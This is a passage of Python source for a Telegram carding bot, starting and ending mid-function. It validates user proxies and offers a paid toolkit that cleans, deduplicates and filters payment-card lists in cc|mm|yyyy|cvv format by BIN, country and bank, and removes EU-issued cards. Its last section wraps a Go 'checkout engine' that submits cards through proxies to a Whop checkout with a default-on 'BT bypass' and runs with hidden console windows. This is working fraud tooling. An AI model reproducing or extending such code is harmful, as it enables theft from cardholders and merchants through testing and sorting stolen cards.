    status_msg = await message.reply(
        f"<b>𝗩𝗮𝗹𝗶𝗱𝗮𝘁𝗶𝗻𝗴</b> {E_LOADING}\n{SEP}\n"
        f"𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴 <code>{total}</code> 𝗽𝗿𝗼𝘅𝗶𝗲𝘀…",
        parse_mode="HTML",
    )

    alive = 0
    dead = 0
    sem = asyncio.Semaphore(10)

    async def check_one(p: str):
        nonlocal alive, dead
        async with sem:
            r = await validate_proxy(p)
            if r["status"] == "Alive":
                await asyncio.to_thread(add_user_proxy, uid, p)
                alive += 1
            else:
                dead += 1

    await asyncio.gather(*(check_one(p) for p in proxy_list))

    await status_msg.edit_text(
        f"<b>𝗠𝗮𝘀𝘀 𝗣𝗿𝗼𝘅𝘆 𝗔𝗱𝗱</b> {E_OK}\n{SEP}\n\n"
        f"{E_BOLT} 𝗧𝗼𝘁𝗮𝗹 -» <code>{total}</code>\n"
        f"{E_OK} 𝗔𝗹𝗶𝘃𝗲 -» <code>{alive}</code>\n"
        f"{E_FAIL} 𝗗𝗲𝗮𝗱 -» <code>{dead}</code>",
        parse_mode="HTML",
        reply_markup=proxy_buttons,
    )


async def proxy_add_message(message: types.Message, state: FSMContext):
    await state.finish()
    await _add_proxies_bulk(message, message.text or "")


async def proxy_add_document(message: types.Message, state: FSMContext):
    await state.finish()
    try:
        file_info = await message.bot.get_file(message.document.file_id)
        raw = await message.bot.download_file(file_info.file_path)
        data = raw.read() if hasattr(raw, "read") else b""
        text = data.decode("utf-8", errors="ignore")
    except Exception:
        await message.reply(
            f"<b>𝗔𝗱𝗱 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗙𝗮𝗶𝗹𝗲𝗱 𝘁𝗼 𝗿𝗲𝗮𝗱 𝗳𝗶𝗹𝗲.",
            parse_mode="HTML",
            reply_markup=proxy_buttons,
        )
        return
    await _add_proxies_bulk(message, text)


async def callback_pxy_remove(call: types.CallbackQuery, state: FSMContext):
    await call.answer()
    uid = call.from_user.id
    proxies = await asyncio.to_thread(get_user_proxies, uid)
    if not proxies:
        await call.answer("𝗡𝗼 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝘁𝗼 𝗿𝗲𝗺𝗼𝘃𝗲", show_alert=True)
        return
    await ProxyStates.waiting_remove.set()
    await call.message.edit_text(
        f"<b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗼𝘅𝘆</b> {E_BOLT}\n{SEP}\n\n"
        f"{E_BOLT} 𝗦𝗲𝗻𝗱 𝗽𝗿𝗼𝘅𝘆 𝘁𝗼 𝗿𝗲𝗺𝗼𝘃𝗲 𝗼𝗿 <code>all</code> 𝘁𝗼 𝗿𝗲𝗺𝗼𝘃𝗲 𝗮𝗹𝗹.",
        parse_mode="HTML",
    )


async def proxy_remove_message(message: types.Message, state: FSMContext):
    await state.finish()
    uid = message.from_user.id
    raw = message.text.strip()
    if raw.lower() == "all":
        await asyncio.to_thread(remove_user_proxy, uid, "all")
        await message.reply(
            f"<b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗼𝘅𝘆</b> {E_OK}\n{SEP}\n\n"
            f"{E_BOLT} 𝗔𝗹𝗹 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝗿𝗲𝗺𝗼𝘃𝗲𝗱.",
            parse_mode="HTML",
            reply_markup=proxy_buttons,
        )
    else:
        ok = await asyncio.to_thread(remove_user_proxy, uid, raw)
        if ok:
            await message.reply(
                f"<b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗼𝘅𝘆</b> {E_OK}\n{SEP}\n\n"
                f"{E_BOLT} 𝗣𝗿𝗼𝘅𝘆 𝗿𝗲𝗺𝗼𝘃𝗲𝗱.",
                parse_mode="HTML",
                reply_markup=proxy_buttons,
            )
        else:
            await message.reply(
                f"<b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
                f"{E_BOLT} 𝗣𝗿𝗼𝘅𝘆 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱.",
                parse_mode="HTML",
                reply_markup=proxy_buttons,
            )


async def callback_pxy_exit(call: types.CallbackQuery):
    await call.message.delete()
    await call.answer("𝗖𝗹𝗼𝘀𝗲𝗱 ✅")


# ── Spoiler Command ──────────────────────────────────────────────────────────

async def spoiler_handler(message: types.Message):
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    args = (message.text or "").split(maxsplit=1)
    arg = args[1].strip().lower() if len(args) > 1 else ""

    if arg == "on":
        set_spoiler(uid, True)
        await message.reply(
            f"<b>𝗦𝗽𝗼𝗶𝗹𝗲𝗿</b> {E_OK}\n{SEP}\n"
            f"➜ 𝗦𝗽𝗼𝗶𝗹𝗲𝗿 𝗺𝗼𝗱𝗲 <b>𝗘𝗻𝗮𝗯𝗹𝗲𝗱</b> — 𝗖𝗖 & 𝗕𝗜𝗡 𝘄𝗶𝗹𝗹 𝗯𝗲 𝗵𝗶𝗱𝗱𝗲𝗻",
            parse_mode="HTML",
        )
    elif arg == "off":
        set_spoiler(uid, False)
        await message.reply(
            f"<b>𝗦𝗽𝗼𝗶𝗹𝗲𝗿</b> {E_FAIL}\n{SEP}\n"
            f"➜ 𝗦𝗽𝗼𝗶𝗹𝗲𝗿 𝗺𝗼𝗱𝗲 <b>𝗗𝗶𝘀𝗮𝗯𝗹𝗲𝗱</b> — 𝗗𝗲𝘁𝗮𝗶𝗹𝘀 𝘀𝗵𝗼𝘄 𝗻𝗼𝗿𝗺𝗮𝗹𝗹𝘆",
            parse_mode="HTML",
        )
    else:
        current = "𝗢𝗡" if is_spoiler_enabled(uid) else "𝗢𝗙𝗙"
        await message.reply(
            f"<b>𝗦𝗽𝗼𝗶𝗹𝗲𝗿</b> {E_BOLT}\n{SEP}\n\n"
            f"{E_BOLT} 𝗦𝘁𝗮𝘁𝘂𝘀 -» <code>{current}</code>\n\n"
            f"<code>/spoiler on</code> ➜ 𝗛𝗶𝗱𝗲 𝗖𝗖 & 𝗕𝗜𝗡\n"
            f"<code>/spoiler off</code> ➜ 𝗦𝗵𝗼𝘄 𝗻𝗼𝗿𝗺𝗮𝗹𝗹𝘆",
            parse_mode="HTML",
        )

# ── Scrapper toolkit (/clean, /split, /fbin, /fco, /fbank) ───────────────────

E_TRASH   = '<tg-emoji emoji-id="5258165702707125574">🗑</tg-emoji>'
E_TOTAL   = '<tg-emoji emoji-id="5296587908906511469">📊</tg-emoji>'
E_GREEN   = '<tg-emoji emoji-id="5260726538302660868">✅</tg-emoji>'


def _need_reply_file(message: types.Message) -> bool:
    return bool(
        message.reply_to_message
        and message.reply_to_message.document
        and (message.reply_to_message.document.file_name or "").endswith(".txt")
    )


async def _download_reply_text(message: types.Message) -> str:
    reply = message.reply_to_message
    if not reply or not reply.document:
        return ""
    fi = await message.bot.get_file(reply.document.file_id)
    raw = await message.bot.download_file(fi.file_path)
    data = raw.read() if hasattr(raw, "read") else b""
    return data.decode("utf-8", errors="ignore")


def _parse_cards_from_text(text: str) -> list[str]:
    cards = []
    for chunk in re.split(r"[\r\n,;]+", text or ""):
        c = _parse_card(chunk.strip())
        if c:
            cards.append(c)
    return cards


def _filter_expired_cards(cards: list[str]) -> tuple[list[str], int]:
    from datetime import datetime
    now = datetime.utcnow()
    live, exp = [], 0
    for c in cards:
        parts = c.split("|")
        if len(parts) < 3:
            live.append(c)
            continue
        try:
            mm = int(parts[1])
            yy = int(parts[2])
            if yy < 100:
                yy += 2000
            if yy < now.year or (yy == now.year and mm < now.month):
                exp += 1
            else:
                live.append(c)
        except (ValueError, IndexError):
            live.append(c)
    return live, exp


def _remove_duplicate_cards(cards: list[str]) -> tuple[list[str], int]:
    seen = set()
    unique = []
    for c in cards:
        key = c.split("|")[0]
        if key not in seen:
            seen.add(key)
            unique.append(c)
    return unique, len(cards) - len(unique)


def _user_tag(message: types.Message) -> str:
    if message.from_user.username:
        return f"@{message.from_user.username}"
    return html.escape(message.from_user.first_name or "User")


def _result_caption(
    title_a: str,
    title_b: str,
    message: types.Message,
    stats: list[tuple[str, str, str]],
    icon: str = None,
    footer_label: str = "𝗖𝗹𝗲𝗮𝗻𝗲𝗱 𝗯𝘆",
) -> str:
    done = icon if icon is not None else E_OK
    lines = [
        f"<b>{title_a}</b> {E_BOLT} <b>{title_b}</b> {done}",
        SEP,
        "",
    ]
    for i, label, value in stats:
        lines.append(f"{i} <b>{label}</b> {E_ARROW} <code>{value}</code>")
    lines.append("")
    lines.append(f"<b>{footer_label}</b> {E_ARROW} {_user_tag(message)} {E_SPARKLE}")
    return "\n".join(lines)


async def _send_file_result(
    message: types.Message,
    status_msg: types.Message,
    cards: list[str],
    caption_html: str,
    prefix: str = "result",
):
    fname = f"@nullPieBot_{prefix}.txt"
    path = os.path.join(tempfile.gettempdir(), fname)
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(cards))
        await status_msg.delete()
        await message.reply_document(
            types.InputFile(path), caption=caption_html, parse_mode="HTML"
        )
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass


async def clean_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝘾𝙡𝙚𝙖𝙣</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 <code>.txt</code> 𝙛𝙞𝙡𝙚 {E_STAR}",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"<b>𝗖𝗹𝗲𝗮𝗻𝗲𝗿</b> {E_BOLT} <b>𝗥𝗲𝘀𝘂𝗹𝘁</b> {E_LOADING}\n{SEP}\n"
        f"➜ 𝗣𝗿𝗼𝗰𝗲𝘀𝘀𝗶𝗻𝗴 𝗰𝗮𝗿𝗱𝘀…",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp_count = _filter_expired_cards(cards)
        unique, dupes = _remove_duplicate_cards(live)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗖𝗹𝗲𝗮𝗻𝗲𝗿", "𝗥𝗲𝘀𝘂𝗹𝘁", message,
                    [
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp_count)),
                        (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                        (E_WARN, "𝗟𝗶𝘃𝗲", "0"),
                    ],
                    icon=E_FAIL,
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗖𝗹𝗲𝗮𝗻𝗲𝗿", "𝗥𝗲𝘀𝘂𝗹𝘁", message,
            [
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗟𝗶𝘃𝗲", str(len(unique))),
                (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp_count)),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
        )
        await _send_file_result(message, status, unique, cap, "cleaned")
    except Exception as e:
        await status.edit_text(
            f"<b>𝘾𝙡𝙚𝙖𝙣</b> {E_FAIL}\n{SEP}\n┗ ➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def split_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2 or not tokens[1].isdigit():
        await message.reply(
            f"<b>𝙎𝙥𝙡𝙞𝙩</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ <code>/split 5</code> (𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 .𝙩𝙭𝙩) {E_STAR}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝙎𝙥𝙡𝙞𝙩</b> {E_WARN}\n{SEP}\n┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 𝙖 <code>.txt</code>",
            parse_mode="HTML",
        )
        return
    num_parts = int(tokens[1])
    if num_parts < 2 or num_parts > 2000:
        await message.reply(
            f"<b>𝙎𝙥𝙡𝙞𝙩</b> {E_WARN}\n{SEP}\n┗ ➜ 𝙎𝙥𝙡𝙞𝙩 𝙗𝙚𝙩𝙬𝙚𝙚𝙣 2-2000.",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"<b>𝗦𝗽𝗹𝗶𝘁𝘁𝗲𝗿</b> {E_BOLT} <b>𝗥𝗲𝘀𝘂𝗹𝘁</b> {E_LOADING}\n{SEP}\n"
        f"➜ 𝗦𝗽𝗹𝗶𝘁𝘁𝗶𝗻𝗴 𝗶𝗻𝘁𝗼 <code>{num_parts}</code>…",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        lines = [l.strip() for l in raw.splitlines() if l.strip()]
        if len(lines) < num_parts:
            await status.edit_text(
                f"<b>𝙎𝙥𝙡𝙞𝙩</b> {E_FAIL}\n{SEP}\n"
                f"┗ ➜ 𝙊𝙣𝙡𝙮 <code>{len(lines)}</code> 𝙡𝙞𝙣𝙚𝙨, 𝙘𝙖𝙣'𝙩 𝙨𝙥𝙡𝙞𝙩 {num_parts}.",
                parse_mode="HTML",
            )
            return
        chunk_size = math.ceil(len(lines) / num_parts)
        parts = [lines[i:i + chunk_size] for i in range(0, len(lines), chunk_size)]
        await status.delete()
        for idx, part in enumerate(parts, 1):
            cap = _result_caption(
                "𝗦𝗽𝗹𝗶𝘁𝘁𝗲𝗿", f"𝗣𝗮𝗿𝘁 {idx}/{len(parts)}", message,
                [
                    (E_BOLT, "𝗣𝗮𝗿𝘁", f"{idx}/{len(parts)}"),
                    (E_OK, "𝗟𝗶𝗻𝗲𝘀", str(len(part))),
                    (E_TOTAL, "𝗧𝗼𝘁𝗮𝗹", str(len(lines))),
                ],
                footer_label="𝗦𝗽𝗹𝗶𝘁 𝗯𝘆",
            )
            fname = f"@nullPieBot_part{idx}.txt"
            path = os.path.join(tempfile.gettempdir(), fname)
            try:
                with open(path, "w", encoding="utf-8") as f:
                    f.write("\n".join(part))
                await message.reply_document(
                    types.InputFile(path), caption=cap, parse_mode="HTML"
                )
            finally:
                try:
                    os.unlink(path)
                except OSError:
                    pass
    except Exception as e:
        await message.reply(
            f"<b>𝙎𝙥𝙡𝙞𝙩</b> {E_FAIL}\n{SEP}\n┗ ➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def fbin_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2 or not tokens[1].isdigit():
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘽𝙄𝙉</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ <code>/fbin 515462</code> (𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 .𝙩𝙭𝙩) {E_STAR}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘽𝙄𝙉</b> {E_WARN}\n{SEP}\n┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 <code>.txt</code>",
            parse_mode="HTML",
        )
        return
    bp = tokens[1][:8]
    status = await message.reply(
        f"<b>𝗙𝗶𝗹𝘁𝗲𝗿</b> {E_BOLT} <b>𝗕𝗜𝗡</b> {E_LOADING}\n{SEP}\n"
        f"➜ <b>𝗕𝗜𝗡</b> {E_ARROW} <code>{bp}</code>",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        filtered = [c for c in live if c.split("|")[0].startswith(bp)]
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗙𝗶𝗹𝘁𝗲𝗿", "𝗕𝗜𝗡", message,
                    [
                        (E_BOLT, "𝗕𝗜𝗡", bp),
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_OK, "𝗟𝗶𝘃𝗲", str(len(live))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp)),
                        (E_WARN, "𝗙𝗼𝘂𝗻𝗱", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗙𝗶𝗹𝘁𝗲𝗿", "𝗕𝗜𝗡", message,
            [
                (E_BOLT, "𝗕𝗜𝗡", bp),
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗙𝗼𝘂𝗻𝗱", str(len(unique))),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, f"fbin_{bp}")
    except Exception as e:
        await status.edit_text(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘽𝙄𝙉</b> {E_FAIL}\n{SEP}\n┗ ➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def _filter_by_bin_field(message: types.Message, label: str, field: str, query: str):
    status = await message.reply(
        f"<b>𝗙𝗶𝗹𝘁𝗲𝗿</b> {E_BOLT} <b>{label}</b> {E_LOADING}\n{SEP}\n"
        f"➜ <b>𝗤𝘂𝗲𝗿𝘆</b> {E_ARROW} <code>{html.escape(query)}</code>",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        filtered = []
        bin_cache: dict[str, dict] = {}
        for c in live:
            b6 = c.split("|")[0][:6]
            if b6 not in bin_cache:
                info = await lookup_bin_info(b6)
                bin_cache[b6] = info or {}
            d = bin_cache[b6]
            if not d:
                continue
            if field == "bank":
                val = (d.get("bank") or "").upper()
            else:
                val = (d.get("country") or d.get("emoji") or "").upper()
                cname = (d.get("country") or "").upper()
                if query.upper() in cname:
                    filtered.append(c)
                    continue
            if query.upper() in val:
                filtered.append(c)
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗙𝗶𝗹𝘁𝗲𝗿", label, message,
                    [
                        (E_BOLT, label, html.escape(query)),
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_OK, "𝗟𝗶𝘃𝗲", str(len(live))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp)),
                        (E_WARN, "𝗙𝗼𝘂𝗻𝗱", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗙𝗶𝗹𝘁𝗲𝗿", label, message,
            [
                (E_BOLT, label, html.escape(query)),
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗙𝗼𝘂𝗻𝗱", str(len(unique))),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, f"f{field}_{query}")
    except Exception as e:
        await status.edit_text(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧</b> {E_FAIL}\n{SEP}\n┗ ➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


_EU_COUNTRIES = {
    "AUSTRIA", "BELGIUM", "BULGARIA", "CROATIA", "CYPRUS", "CZECH REPUBLIC",
    "CZECHIA", "DENMARK", "ESTONIA", "FINLAND", "FRANCE", "GERMANY", "GREECE",
    "HUNGARY", "IRELAND", "ITALY", "LATVIA", "LITHUANIA", "LUXEMBOURG", "MALTA",
    "NETHERLANDS", "POLAND", "PORTUGAL", "ROMANIA", "SLOVAKIA", "SLOVENIA",
    "SPAIN", "SWEDEN",
}
_EU_ISO2 = {
    "AT", "BE", "BG", "HR", "CY", "CZ", "DK", "EE", "FI", "FR", "DE", "GR",
    "HU", "IE", "IT", "LV", "LT", "LU", "MT", "NL", "PL", "PT", "RO", "SK",
    "SI", "ES", "SE",
}


def _is_eu_bin(info: dict) -> bool:
    country = (info.get("country") or "").upper().strip()
    if country in _EU_COUNTRIES:
        return True
    emoji = (info.get("emoji") or "").upper().strip()
    if emoji in _EU_ISO2:
        return True
    return False


async def feu_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝙀𝙐</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 <code>.txt</code> {E_STAR}",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"<b>𝗙𝗶𝗹𝘁𝗲𝗿</b> {E_BOLT} <b>𝗘𝗨</b> {E_LOADING}\n{SEP}\n"
        f"➜ 𝗣𝗮𝗿𝘀𝗶𝗻𝗴 𝗰𝗮𝗿𝗱𝘀…",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        total = len(live)
        if not total:
            await status.edit_text(
                f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝙀𝙐</b> {E_FAIL}\n{SEP}\n"
                f"┗ ➜ 𝙉𝙤 𝙡𝙞𝙫𝙚 𝙘𝙖𝙧𝙙𝙨 𝙞𝙣 𝙛𝙞𝙡𝙚 {E_WARN}",
                parse_mode="HTML",
            )
            return
        filtered: list[str] = []
        eu_hits = 0
        bin_cache: dict[str, dict] = {}
        last_edit = 0
        for idx, c in enumerate(live, 1):
            b6 = c.split("|")[0][:6]
            if b6 not in bin_cache:
                info = await lookup_bin_info(b6)
                bin_cache[b6] = info or {}
            d = bin_cache[b6]
            if d and _is_eu_bin(d):
                eu_hits += 1
            else:
                filtered.append(c)
            if idx - last_edit >= 25 or idx == total:
                last_edit = idx
                try:
                    await status.edit_text(
                        f"<b>𝗙𝗶𝗹𝘁𝗲𝗿</b> {E_BOLT} <b>𝗘𝗨</b> {E_LOADING}\n{SEP}\n\n"
                        f"{E_BOLT} <b>𝗦𝗰𝗮𝗻𝗻𝗲𝗱</b> {E_ARROW} <code>{idx}/{total}</code>\n"
                        f"{E_TRASH} <b>𝗘𝗨 𝗛𝗶𝘁𝘀</b> {E_ARROW} <code>{eu_hits}</code>\n"
                        f"{E_OK} <b>𝗞𝗲𝗽𝘁</b> {E_ARROW} <code>{len(filtered)}</code>",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗙𝗶𝗹𝘁𝗲𝗿", "𝗘𝗨", message,
                    [
                        (E_TOTAL, "𝗧𝗼𝘁𝗮𝗹", str(total)),
                        (E_TRASH, "𝗘𝗨 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", str(eu_hits)),
                        (E_WARN, "𝗡𝗼𝗻-𝗘𝗨", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗙𝗶𝗹𝘁𝗲𝗿", "𝗘𝗨", message,
            [
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(total)),
                (E_OK, "𝗡𝗼𝗻-𝗘𝗨", str(len(unique))),
                (E_TRASH, "𝗘𝗨 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", str(eu_hits)),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, "feu_nonEU")
    except Exception as e:
        await status.edit_text(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝙀𝙐</b> {E_FAIL}\n{SEP}\n"
            f"┗ ➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def fco_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2:
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘾𝙤𝙪𝙣𝙩𝙧𝙮</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ <code>/fco US</code> (𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 .𝙩𝙭𝙩) {E_STAR}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘾𝙤𝙪𝙣𝙩𝙧𝙮</b> {E_WARN}\n{SEP}\n┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 <code>.txt</code>",
            parse_mode="HTML",
        )
        return
    await _filter_by_bin_field(message, "𝗖𝗼𝘂𝗻𝘁𝗿𝘆", "country", " ".join(tokens[1:]))


async def fbank_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2:
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘽𝙖𝙣𝙠</b> {E_WARN}\n{SEP}\n"
            f"┗ ➜ <code>/fbank Chase</code> (𝙧𝙚𝙥𝙡𝙮 𝙩𝙤 .𝙩𝙭𝙩) {E_STAR}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"<b>𝙁𝙞𝙡𝙩𝙚𝙧 𝘽𝙖𝙣𝙠</b> {E_WARN}\n{SEP}\n┗ ➜ 𝙍𝙚𝙥𝙡𝙮 𝙩𝙤 <code>.txt</code>",
            parse_mode="HTML",
        )
        return
    await _filter_by_bin_field(message, "𝗕𝗮𝗻𝗸", "bank", " ".join(tokens[1:]))


# ── /wp Go checkout engine bridge (whop_checkout.go) ─────────────────────────
# The /wp engine is the prebuilt Go binary (wp_checkout.exe on Windows,
# wp_checkout_linux / wp_checkout on POSIX) built from whop_checkout.go in this
# directory. If the binary is missing or older than the Go source it is rebuilt
# with `go build` when Go is available. Answers are fed on stdin in prompt
# order: checkout id, card CC|MM|YY|CVC, email, proxy input, debug (y/n).
# BT bypass is always default-on (no BIN spec, CVC preserved) and is not prompted.
# The outcome is read from the $WP_RESULT_FILE JSON, with the
# stdout OUTCOME paragraph as fallback.

_WP_SRC_DIR = os.path.dirname(os.path.abspath(__file__))
_WP_GO_SOURCE = os.path.join(_WP_SRC_DIR, "whop_checkout.go")
_WP_GO_BUILD_LOCK = threading.Lock()
_WP_GO_DEADLINE_EXTRA = 240.0  # per-card kill deadline = budget + this
_WP_GO_TAG_RE = re.compile(r"\[(\s*OK\s*|WARN|FAIL|INFO|DEBUG)\]")


def _wp_no_window_kwargs() -> dict:
    """Hide console windows for child processes on Windows."""
    if os.name == "nt":
        return {"creationflags": int(getattr(subprocess, "CREATE_NO_WINDOW", 0))}
    return {}


def _wp_go_binary_names() -> list[str]:
    return ["wp_checkout.exe"] if os.name == "nt" else ["wp_checkout_linux", "wp_checkout"]


def _wp_go_build(go: str, target: str, src: str) -> bool:
    """Build src to target via go build. Returns True on success."""
    tmp = f"{target}.tmp{os.getpid()}"
    env = os.environ.copy()
    env.setdefault("CGO_ENABLED", "0")
    try:
        res = subprocess.run(
            [go, "build", "-o", tmp, src],
            cwd=_WP_SRC_DIR, env=env,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding="utf-8", errors="replace", timeout=300,
            **_wp_no_window_kwargs(),
        )
    except (OSError, subprocess.SubprocessError):
        try:
            os.remove(tmp)
        except OSError:
            pass
        return False
    if res.returncode != 0 or not os.path.isfile(tmp):
        try:
            os.remove(tmp)
        except OSError:
            pass
        return False
    try:
        os.replace(tmp, target)
    except OSError:
        try:
            os.remove(tmp)
        except OSError:
            pass
        return False
    return True


def _wp_ensure_executable(path: str) -> str:
    """POSIX checkouts from Git may lack +x on the prebuilt binary."""
    if os.name != "nt":
        try:
            mode = os.stat(path).st_mode
            if not (mode & 0o111):
                os.chmod(path, mode | 0o755)
        except OSError:
            pass
    return path


def _wp_go_binary_path() -> str:
    """Locate the Go checkout binary for this OS. Rebuilds from whop_checkout.go
    when the binary is missing or older than the source and Go is available.
    Raises RuntimeError with a clear message if neither is usable."""
    names = _wp_go_binary_names()
    existing = [os.path.join(_WP_SRC_DIR, n) for n in names if os.path.isfile(os.path.join(_WP_SRC_DIR, n))]
    src_exists = os.path.isfile(_WP_GO_SOURCE)
    src_mtime = os.path.getmtime(_WP_GO_SOURCE) if src_exists else None
    if existing and (src_mtime is None or os.path.getmtime(existing[0]) >= src_mtime):
        return _wp_ensure_executable(existing[0])
    go = shutil.which("go")
    if not src_exists:
